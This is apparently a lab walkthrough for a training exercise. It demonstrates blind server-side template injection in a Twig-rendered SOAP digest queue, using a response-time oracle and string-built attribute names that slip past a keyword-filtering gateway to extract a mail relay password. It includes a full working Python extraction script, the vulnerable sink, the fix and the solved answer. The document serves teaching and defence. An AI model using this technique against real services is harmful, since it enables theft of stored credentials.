# Walkthrough: Digest queue: the same answer, a different time (SOAP-VH-03)

**Engine:** Twig 3.31.1 on PHP 8.3.37 (worker `api-vh-digest`) · **Account:** `priya.raman` ·
**API:** SOAP 1.1, `http://127.0.0.1:8580/soap/v2/TemplateService`

The goal is the outbound mail relay's 8-character password (lowercase letters and digits), submitted on the lab
page. The digest queue never returns the rendered digest, an error, or anything that depends on the template:
only the time it takes to answer does.

| Step | Where | What | Technique |
|---|---|---|---|
| 1 | SOAP | `QueueDigest` answers `accepted=true` whatever the body does, errors included | |
| 2 | SOAP | a loop that runs only when a condition holds makes the answer slow: a calibrated timing oracle | blind |
| 3 | SOAP | `attribute()` with names joined by `~` gets past the gateway; `slice()` reads one character | |
| 4 | SOAP, page | a binary search per character, then the password on the lab page | blind |

## 1. An answer that never changes

Sign in as `priya.raman` and copy the key from **My account → API access**. The Developers page lists
TemplateService 3.0 (`GetDigestSchedule`, `QueueDigest`) at `/soap/v2/TemplateService?wsdl`:

```bash
export KEY=<your key from /account>
curl -s 'http://127.0.0.1:8580/soap/v2/TemplateService?wsdl' | grep '<wsdl:documentation>'
```

```
  <wsdl:documentation>NexaFlow TemplateService 3.0: the approvals digest, the daily e-mail that lists the purchase requests waiting for each approver. SOAP 1.1. Authenticate with your NexaFlow API key in the X-API-Key HTTP header. Messages pass the XML gateway: values of at most 300 characters, no credentials and no index expressions.</wsdl:documentation>
      <wsdl:documentation>When the approvals digest is sent, and to whom.</wsdl:documentation>
      <wsdl:documentation>Queues the approvals digest with your subject and body for the next send window. The digest is rendered when it is queued; the answer only confirms that it was accepted. Templates use the workflow notification syntax, for example {{ approvals|length }} requests are waiting. Variables: approvals (a list; each with number, amount, currency, department, requester, vendor), approver.full_name, approver.email, workflow.name, tenant.name and tenant.support_email.</wsdl:documentation>
```

*The digest is rendered when it is queued*: the work happens before the answer. The schedule shows what a digest
would hold:

```bash
printf '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaflow:templates:v2"><soap:Body><t:GetDigestSchedule/></soap:Body></soap:Envelope>' |
  curl -s http://127.0.0.1:8580/soap/v2/TemplateService -H 'Content-Type: text/xml; charset=utf-8' \
    -H 'SOAPAction: "urn:nexaflow:templates:v2#GetDigestSchedule"' -H "X-API-Key: $KEY" --data-binary @-
```

```xml
…<tns:GetDigestScheduleResponse xmlns:tns="urn:nexaflow:templates:v2"><frequency>daily</frequency><sendAt>07:30</sendAt><timezone>Europe/London</timezone><recipients>approvers</recipients><pendingRequests>18</pendingRequests></tns:GetDigestScheduleResponse>…
```

Define `qd` to queue a digest with a body and print the status, the firewall rule, the time taken and the answer:

```bash
qd() { out=$(printf '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaflow:templates:v2"><soap:Body><t:QueueDigest><subject>Approvals waiting</subject><body>%s</body></t:QueueDigest></soap:Body></soap:Envelope>' "$1" |
  curl -s -w "\n%{http_code} %header{x-firewall-rule} %{time_total}s" http://127.0.0.1:8580/soap/v2/TemplateService \
    -H 'Content-Type: text/xml; charset=utf-8' -H 'SOAPAction: "urn:nexaflow:templates:v2#QueueDigest"' \
    -H "X-API-Key: $KEY" --data-binary @-)
  printf '%s %s\n' "$(tail -n1 <<<"$out")" "$(grep -o -E '<accepted>[^<]*</accepted>|<faultstring[^>]*>[^<]*' <<<"$out")"; }
qd '{{ approvals|length }} requests are waiting for {{ approver.full_name }}.'
qd '{{ approvals|nosuchfilter }}'
qd '{% if %}'
```

```
200  0.037231s <accepted>true</accepted>
200  0.037310s <accepted>true</accepted>
200  0.033689s <accepted>true</accepted>
```

A valid digest, an unknown filter and a syntax error give the same answer (each response also carries a new
reference such as `DG-261203-EAD051`). The obvious question is refused by the XML gateway, which reads the parsed
values after NFKC normalisation:

```bash
qd '{{ tenant.mail_relay.password }}'
qd '{{ tenant.mail_relay }}'
qd "{{ tenant['x'] }}"
```

```
500 TS-3101 0.002030s <faultstring xml:lang="en">The request was blocked by the XML firewall (rule TS-3101).
500 TS-3102 0.002039s <faultstring xml:lang="en">The request was blocked by the XML firewall (rule TS-3102).
500 TS-3103 0.002284s <faultstring xml:lang="en">The request was blocked by the XML firewall (rule TS-3103).
```

`password` (TS-3101), `mail_relay` (TS-3102), `[` (TS-3103) and values over 300 characters (TS-LEN) are refused.

## 2. Time as the answer

A body that loops only when a condition holds costs measurable time exactly when the condition is true. In Twig,
two nested `for` loops over ranges, with nothing in them. Calibrate with a condition that is always true and one
that is always false, three times each:

```bash
SLOW='{% for a in 1..40000 %}{% for b in 1..1000 %}{% endfor %}{% endfor %}'
for c in '1 == 1' '1 == 1' '1 == 1' '1 == 2' '1 == 2' '1 == 2'; do printf '%-8s ' "$c"; qd "{% if $c %}$SLOW{% endif %}"; done
```

```
1 == 1   200  1.388891s <accepted>true</accepted>
1 == 1   200  1.402715s <accepted>true</accepted>
1 == 1   200  1.414954s <accepted>true</accepted>
1 == 2   200  0.068716s <accepted>true</accepted>
1 == 2   200  0.073705s <accepted>true</accepted>
1 == 2   200  0.036026s <accepted>true</accepted>
```

These are the times measured on this range: about 1.4 s when the condition holds, under 0.08 s when it does not.
The medians are 1.40 s and 0.07 s, so a threshold near their midpoint (the loop below uses 0.73 s) separates true
from false with a wide margin on both sides: one digest per question is enough, and the script asks twice more
only when a time falls within a quarter of the gap of the threshold. The loop is sized to stay well inside the
service's time limit; a loop so large that every digest timed out would answer nothing.

## 3. Names the gateway cannot read

The gateway matches the text it is sent; Twig builds strings at run time. `attribute(object, name)` looks an
attribute up by a computed name, `~` joins strings, and `slice(start, length)` reads a character without brackets:

```bash
P="attribute(attribute(tenant,'mail_'~'relay'),'pass'~'word')"
for c in "attribute(tenant,'mail_'~'relay') is defined" "$P is defined" "$P|length == 8" "$P|length == 9" \
         "$P|slice(0,1) >= 'i'" "$P|slice(0,1) >= 'r'" "$P|slice(0,1) >= 'm'"; do
  printf '%-70s ' "$c"; qd "{% if $c %}$SLOW{% endif %}"; done
```

```
attribute(tenant,'mail_'~'relay') is defined                           200  1.459595s <accepted>true</accepted>
attribute(attribute(tenant,'mail_'~'relay'),'pass'~'word') is defined  200  1.407699s <accepted>true</accepted>
attribute(attribute(tenant,'mail_'~'relay'),'pass'~'word')|length == 8 200  1.484255s <accepted>true</accepted>
attribute(attribute(tenant,'mail_'~'relay'),'pass'~'word')|length == 9 200  0.070038s <accepted>true</accepted>
attribute(attribute(tenant,'mail_'~'relay'),'pass'~'word')|slice(0,1) >= 'i' 200  0.068566s <accepted>true</accepted>
attribute(attribute(tenant,'mail_'~'relay'),'pass'~'word')|slice(0,1) >= 'r' 200  0.035114s <accepted>true</accepted>
attribute(attribute(tenant,'mail_'~'relay'),'pass'~'word')|slice(0,1) >= 'm' 200  0.057856s <accepted>true</accepted>
```

The tenant in the digest's context has a `mail_relay` whose `password` is 8 characters long, and its first
character is before `i`. A whole probe is 165 characters, inside the 300-character limit.

## 4. A binary search per character

Strings compare character by character, so `password|slice(i,1) >= c` holds exactly when character `i` is `c` or
later in `0-9a-z` (digits sort before letters). Halving the 36 candidates takes five or six digests a character.
The first character, by hand:

```bash
A=0123456789abcdefghijklmnopqrstuvwxyz; lo=0; hi=35
while [ $lo -lt $hi ]; do
  mid=$(( (lo+hi+1)/2 )); ch=${A:$mid:1}
  r=$(qd "{% if $P|slice(0,1) >= '$ch' %}$SLOW{% endif %}"); t=$(awk '{print $2}' <<<"$r"); t=${t%s}
  printf ">= '%s'  %s\n" "$ch" "$r"
  if awk "BEGIN{exit !($t > 0.73)}"; then lo=$mid; else hi=$((mid-1)); fi
done; echo "first character: ${A:$lo:1}"
```

```
>= 'i'  200  0.036526s <accepted>true</accepted>
>= '9'  200  0.047062s <accepted>true</accepted>
>= '4'  200  1.389738s <accepted>true</accepted>
>= '6'  200  1.389762s <accepted>true</accepted>
>= '7'  200  1.381482s <accepted>true</accepted>
>= '8'  200  1.695874s <accepted>true</accepted>
first character: 8
```

`solution.py` below does the same for all eight characters (`slice(0,1)` … `slice(7,1)`), confirms the password
with `==` (one more slow digest) and submits it. Submit it yourself on the lab page under **Check your solution**:
the validator compares it with the password it generated at the last reset and checks that at least one digest
was rendered by the vulnerable build since then.

## 5. Source to sink

1. `services/web/nexaflow/soap/__init__.py`, `_call()` (line 223): `service.firewall.screen(…)` (line 241) runs
   TemplateService v2's `MessageRules("TS", max_bytes=8_192, max_length=300, …)` (`soap/v2.py`, line 175;
   `MessageRules.screen()`, `soap/firewall.py`, line 52) on every parsed value, after NFKC. Names built with `~`
   and read with `slice()` contain none of its strings.
2. `queue_digest()` (`soap/v2.py`, line 158) loads the five newest pending purchase requests, calls
   `workers.call("digest.queue", …)` and **waits** for it, then returns `<accepted>true</accepted>` and a new
   reference whatever the service answered.
3. Sink: `services/worker-php/src/Labs/VhDigestQueue.php`, `VhDigestQueue::vulnerableQueue()` (region
   `vulnerable`, lines 49–64):

   ```php
   $context['tenant'] = self::TENANT + ['mail_relay' => self::RELAY + ['password' => self::relayPassword()]];
   $twig = new Environment(new ArrayLoader(), ['autoescape' => 'html', 'cache' => false, 'strict_variables' => false]);
   try {
       // Rendered now, before queueing: the integration only learns that the digest was accepted.
       $twig->createTemplate($subject, 'digest_subject')->render($context);   // SINK
       $twig->createTemplate($body, 'digest_body')->render($context);         // SINK
   } catch (\Throwable) {
       // dropped quietly, like undeliverable mail
   }
   ```

## 6. Why it works

The digest is an unsandboxed Twig template rendered with the tenant's live settings, credentials included. The
developers hid everything a template could say (the output, the errors, even the status), but the render still
happens before the answer, so the time it takes is an answer too. The gateway's denylist only blocks spellings:
Twig computes names at run time.

## 7. The fix

On the patched build the calibration fails: whatever the condition, the digest is queued in the same time.

```bash
for c in '1 == 1' '1 == 2' "$P|length == 8"; do printf '%-8s ' "$c"; qd "{% if $c %}$SLOW{% endif %}"; done
```

```
1 == 1   200  0.024933s <accepted>true</accepted>
1 == 2   200  0.024492s <accepted>true</accepted>
attribute(attribute(tenant,'mail_'~'relay'),'pass'~'word')|length == 8 200  0.026728s <accepted>true</accepted>
```

`secureQueue()` (region `secure`, lines 66–114) never compiles the digest: the documented merge fields
(`{{ approvals }}`, `{{ approver.full_name }}`, `{{ workflow.name }}`, `{{ tenant.name }}` …, with an optional
`upper`, `lower`, `title` or `length` filter) are replaced by value and everything else is printed as text, so no
loop or condition ever runs. The relay settings are not in the digest's data at all. Ordinary digests are
accepted as before.

## 8. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580 --academy http://127.0.0.1:8590
```

```
[0] signed in as priya.raman; API key nfk_f66c…
[1] valid digest: accepted=true (0.06 s); broken digest: accepted=true (0.03 s); direct reference: HTTP 500, rule TS-3101
[2] calibrated: true 1.39 s, false 0.04 s, threshold 0.72 s
[2] attribute(attribute(tenant,'mail_'~'relay'),'pass'~'word')|length == 8: slow, so it holds
    p
    pm
    pm3
    pm3w
    pm3wy
    pm3wyd
    pm3wyd2
    pm3wyd2b
[3] relay password pm3wyd2b (50 digests, confirmed with ==)
[4] submitted on the lab page: accepted, lab solved
OBJECTIVE: the mail relay password is pm3wyd2b
```

This run took 40.5 s, most of it in the slow digests. On the patched build it stops after the six calibration
digests with `BLOCKED at step 2: queueing takes the same time whatever the template does (true 0.02 s, false
0.06 s)` and exits with status 1, without submitting anything.

The full script (`solution.py`, Python 3 standard library only):

```python
#!/usr/bin/env python3
"""SOAP-VH-03 Digest queue: the same answer, a different time. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580 --academy http://127.0.0.1:8590

TemplateService v2 QueueDigest always answers <accepted>true</accepted> and swallows render errors, but it
renders the digest (Twig, with the tenant's mail relay settings) before it answers. A condition that runs a
nested loop only when it holds makes the answer slow exactly when the condition is true. The script calibrates
that oracle, gets past the XML gateway (no "password", "mail_relay" or "[") with attribute() and names joined by
~, reads one character at a time with slice() and a binary search over 0-9a-z (about six digests a character),
and submits the password on the lab page.
Python 3 standard library only. Exit status 0: the dashboard accepted the password; 1: a step was blocked (the
patched build stops at step 2).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import statistics
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

LAB_ID = "api-soap-vh-digest-timing"
SERVICE = "/soap/v2/TemplateService"
NS = "urn:nexaflow:templates:v2"
SOAP_ENV = "http://schemas.xmlsoap.org/soap/envelope/"
ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"       # sorted: digits before letters
LENGTH = 8
# tenant.mail_relay.password without the words or the brackets the gateway refuses
PASSWORD = "attribute(attribute(tenant,'mail_'~'relay'),'pass'~'word')"
SLOW = "{% for a in 1..40000 %}{% for b in 1..1000 %}{% endfor %}{% endfor %}"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class SoapAnswer:
    """A SOAP response: the element in the Body, or its fault."""

    def __init__(self, status: int, headers, raw: bytes):
        self.status, self.headers, self.raw = status, headers, raw
        self.text = raw.decode("utf-8", "replace")
        try:
            body = ET.fromstring(raw).find(f"{{{SOAP_ENV}}}Body")
            self.element = body[0] if body is not None and len(body) else None
        except ET.ParseError:
            self.element = None

    @property
    def fault(self) -> str | None:
        if self.element is not None and self.element.tag == f"{{{SOAP_ENV}}}Fault":
            return self.element.findtext("faultstring") or ""
        return None

    def value(self, name: str) -> str | None:
        return None if self.element is None or self.fault is not None else self.element.findtext(name)


class Browser:
    """A cookie-keeping browser session for HTML forms with a CSRF token."""

    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict, csrf_from: str | None = None) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(csrf_from or path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()


class NexaFlow(Browser):
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for SOAP."""

    def __init__(self, app: str, user: str, password: str):
        super().__init__(app)
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def soap(self, op: str, body: str) -> SoapAnswer:
        data = (f'<?xml version="1.0" encoding="utf-8"?>\n<soap:Envelope xmlns:soap="{SOAP_ENV}">'
                f"<soap:Body>{body}</soap:Body></soap:Envelope>").encode()
        req = urllib.request.Request(self.base + SERVICE, data=data, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#{op}"'})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return SoapAnswer(resp.status, resp.headers, resp.read())
        except urllib.error.HTTPError as err:
            return SoapAnswer(err.code, err.headers, err.read())


def queue(nf: NexaFlow, body: str) -> tuple[SoapAnswer, float]:
    """Queue a digest; returns the answer and the seconds it took."""
    request = (f'<t:QueueDigest xmlns:t="{NS}"><subject>Approvals waiting</subject>'
               f"<body>{html.escape(body, quote=False)}</body></t:QueueDigest>")
    started = time.perf_counter()
    answer = nf.soap("QueueDigest", request)
    return answer, time.perf_counter() - started


class Oracle:
    """A condition holds when the digest that loops only if it holds takes clearly longer to queue."""

    def __init__(self, nf: NexaFlow):
        self.nf, self.checks = nf, 0
        self.fast = self.slow = self.threshold = 0.0

    def time(self, condition: str) -> float:
        answer, seconds = queue(self.nf, "{%% if %s %%}%s{%% endif %%}" % (condition, SLOW))
        self.checks += 1
        if answer.fault is not None or answer.value("accepted") != "true":
            raise Blocked(f"step 2: the digest was not accepted ({answer.status}: {answer.fault})")
        return seconds

    def calibrate(self) -> None:
        slow = [self.time("1 == 1") for _ in range(3)]
        fast = [self.time("1 == 2") for _ in range(3)]
        self.slow, self.fast = statistics.median(slow), statistics.median(fast)
        self.threshold = (self.slow + self.fast) / 2
        if self.slow < 3 * self.fast or self.slow - self.fast < 0.4:
            raise Blocked(f"step 2: queueing takes the same time whatever the template does "
                          f"(true {self.slow:.2f} s, false {self.fast:.2f} s)")

    def holds(self, condition: str) -> bool:
        seconds = self.time(condition)
        margin = (self.slow - self.fast) / 4
        if abs(seconds - self.threshold) < margin:              # too close to call: ask twice more
            seconds = statistics.median([seconds, self.time(condition), self.time(condition)])
        return seconds > self.threshold


def extract(oracle: Oracle) -> str:
    """Binary search, one character at a time: char >= c holds exactly when the character is c or later."""
    found = ""
    for i in range(LENGTH):
        low, high = 0, len(ALPHABET) - 1
        while low < high:
            mid = (low + high + 1) // 2
            if oracle.holds(f"{PASSWORD}|slice({i},1) >= '{ALPHABET[mid]}'"):
                low = mid
            else:
                high = mid - 1
        found += ALPHABET[low]
        print(f"    {found}")
    return found


def submit(academy: str, secret: str) -> bool:
    """Submit the password on the lab page, the way the dashboard's form does, and read the lab's status."""
    dashboard = Browser(academy)
    try:
        dashboard.post_form(f"/labs/{LAB_ID}/submit", {"secret": secret}, csrf_from=f"/labs/{LAB_ID}")
        for _ in range(20):
            status = json.loads(dashboard.page(f"/api/labs/{LAB_ID}/status"))
            if status.get("solved"):
                return True
            time.sleep(0.5)
    except (urllib.error.URLError, ValueError, AttributeError) as exc:
        raise Blocked(f"step 4: the dashboard at {academy} did not take the answer ({exc})") from None
    return False


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")

    # 1. The answer is always the same; the gateway refuses the obvious names.
    legit, seconds = queue(nf, "{{ approvals|length }} requests are waiting for {{ approver.full_name }}.")
    broken, broken_s = queue(nf, "{{ approvals|nosuchfilter }}")
    blocked, _ = queue(nf, "{{ tenant.mail_relay.password }}")
    print(f"[1] valid digest: accepted={legit.value('accepted')} ({seconds:.2f} s); broken digest: "
          f"accepted={broken.value('accepted')} ({broken_s:.2f} s); direct reference: HTTP {blocked.status}, "
          f"rule {blocked.headers.get('X-Firewall-Rule')}")

    # 2. The time is the answer: a loop that runs only when the condition holds.
    oracle = Oracle(nf)
    oracle.calibrate()
    print(f"[2] calibrated: true {oracle.slow:.2f} s, false {oracle.fast:.2f} s, threshold {oracle.threshold:.2f} s")
    if not oracle.holds(f"{PASSWORD}|length == {LENGTH}"):
        raise Blocked("step 2: the template context holds no relay password of that length")
    print(f"[2] {PASSWORD}|length == {LENGTH}: slow, so it holds")

    # 3. Extract the password, then confirm it with ==.
    secret = extract(oracle)
    if not oracle.holds(f"{PASSWORD} == '{secret}'"):
        raise Blocked(f"step 3: the extracted value {secret} does not match")
    print(f"[3] relay password {secret} ({oracle.checks} digests, confirmed with ==)")

    # 4. Submit it on the dashboard.
    if not submit(args.academy, secret):
        raise Blocked("step 4: the dashboard did not accept the password")
    print("[4] submitted on the lab page: accepted, lab solved")
    return secret


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--academy", default="http://127.0.0.1:8590", help="training dashboard base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        secret = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the mail relay password is {secret}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
